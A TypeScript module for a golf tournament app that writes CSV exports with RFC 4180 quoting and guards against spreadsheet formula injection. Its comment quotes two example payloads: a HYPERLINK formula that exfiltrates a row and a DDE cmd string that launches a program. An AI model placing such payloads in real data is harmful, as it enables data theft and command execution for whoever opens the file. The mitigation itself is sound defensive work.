import { missedTheCut } from "./ranked-score";

/**
 * Writing a CSV that a spreadsheet will not execute.
 *
 * Two separate jobs, and the export had only half of the first one.
 *
 * RFC 4180 quoting decides where the cells are. The old escape tested
 * `/[",\n]/` and missed `\r`, which is enough on its own: a lone carriage
 * return inside an unquoted field ends the record early in Excel, so one
 * pasted-in name silently shifts every column after it.
 *
 * Formula injection decides whether the file is a document or a program. A
 * cell beginning `=`, `+`, `-`, `@`, tab or CR is a formula to Excel, Sheets
 * and LibreOffice alike, and quoting does NOT stop it — the quotes are
 * stripped before evaluation. `=HYPERLINK("http://…"&A1,"Click")` in a player
 * name exfiltrates the row it lands next to when the club opens the export;
 * `=cmd|'/c calc'!A0` is the DDE variant. This matters here more than in most
 * apps because a name on this export can come from the public registration
 * form, which is unauthenticated by design.
 *
 * The mitigation is a leading apostrophe, which those three all read as "this
 * cell is text". It is applied only to cells that are not plain numbers,
 * because a golf export is full of `-2` and `+1` — leading `-` and `+` are
 * to-par, not an attack, and mangling them would break every scoreboard this
 * feature exists to print.
 */

/** Cells starting with one of these are evaluated rather than displayed. */
const FORMULA_LEAD = /^[=+\-@\t\r]/;

/** A cell that is only a number — including the golf ones, `-2` and `+1`. */
const PLAIN_NUMBER = /^[+-]?(\d+\.?\d*|\.\d+)$/;

/** Quoting is required for the RFC delimiters, and for edge whitespace that a
 *  reader would otherwise trim away. */
const NEEDS_QUOTES = /[",\r\n]|^\s|\s$/;

/**
 * One cell, ready to sit between commas.
 *
 * Exported so it can be tested directly and reused by any other export — the
 * reason this defect existed at all is that the rule lived inline in a
 * component where nothing could reach it.
 */
export function csvCell(value: string | number | null | undefined): string {
  const raw = value === null || value === undefined ? "" : String(value);

  const safe =
    FORMULA_LEAD.test(raw) && !PLAIN_NUMBER.test(raw)
      ? // Not `\t` or a space: those are themselves stripped or ambiguous.
        // The apostrophe is what spreadsheets specifically read as "text".
        `'${raw}`
      : raw;

  return NEEDS_QUOTES.test(safe) ? `"${safe.replace(/"/g, '""')}"` : safe;
}

/**
 * Rows to a CSV document. CRLF line endings, as RFC 4180 specifies and as
 * Excel on Windows expects.
 */
export function toCsv(rows: (string | number | null | undefined)[][]): string {
  return rows.map((row) => row.map(csvCell).join(",")).join("\r\n");
}

/** U+FEFF. Excel on Windows opens a CSV as ANSI unless the file starts with it, so "Séan" reads "SÃ©an". */
export const BYTE_ORDER_MARK = String.fromCharCode(0xfeff);

/**
 * THE ONE WAY A CSV LEAVES THE APP (H14 F1): rows to the text of a file, with the byte-order mark in front so a name
 * with an accent opens whole in Excel. Every download calls this (the reports, the entry-list template); the importer
 * strips the mark again (`matchColumn`). `endWithNewline` is for a file that is one line, which a reader expects closed.
 */
export function csvDocument(rows: (string | number | null | undefined)[][], endWithNewline = false): string {
  return `${BYTE_ORDER_MARK}${toCsv(rows)}${endWithNewline ? "\r\n" : ""}`;
}

/** The few facts about a standings row that say where it stands. */
export interface ExportRowStatus {
  rank: number;
  ranked: boolean;
  advancing?: boolean;
  tiedAtCut?: boolean;
  /** "draw" where a cut's countback left the tie to be drawn by lot. */
  cutTieBy?: "" | "playoff" | "draw";
  missedCut?: string;
  /** Their score at the cut, on a row placed behind a final scored another way. */
  cutScore?: string;
  withdrew?: boolean;
  /** Withdrew before teeing off (PR B): DNS. */
  didNotStart?: boolean;
  disqualified?: boolean;
  /** The closed round this player has no card for — "Round 1" — or "". */
  missedRound?: string;
}

/**
 * A ROW'S STATUS IN THE STANDINGS EXPORT (2026-10-08).
 *
 * The same reasons the boards print, in the copy that outlives the screen: a
 * disqualified, withdrawn or cut player exported as "Eliminated", which is
 * neither their status nor what a committee would write. A tie for the last
 * qualifying place is neither Advancing nor Eliminated until it is settled.
 */
export function exportStatus(r: ExportRowStatus, qualifying = true): string {
  if (r.disqualified) return "DQ";
  if (r.withdrew) return "WD";
  if (r.didNotStart) return "DNS";
  if (r.cutScore) return missedTheCut(r.cutScore);
  if (r.missedCut) return "Missed the cut";
  // A player with no card for a closed round did not play it — the board's
  // own words (grid cell T48), not "Eliminated".
  if (r.missedRound) return `Didn't play ${r.missedRound}`;
  /**
   * NOTHING TO ADVANCE TO, NOTHING TO BE ELIMINATED FROM (2026-10-09).
   * Advancing is a cut or a knockout ahead of this round; without one
   * `advancing` is false for everybody, and an ordinary medal's export read
   * "Eliminated" against its winner. A ranked row then has nothing to note.
   */
  if (!qualifying) return r.ranked ? "" : "Not ranked";
  if (r.tiedAtCut) return r.cutTieBy === "draw" ? "Tied — draw to decide" : "Tied — play-off to decide";
  return r.advancing ? "Advancing" : "Eliminated";
}

/** No place is a blank cell, never a 0 — a spreadsheet reads 0 as a rank. */
export function exportRank(r: ExportRowStatus): string {
  return r.ranked && r.rank > 0 ? String(r.rank) : "";
}
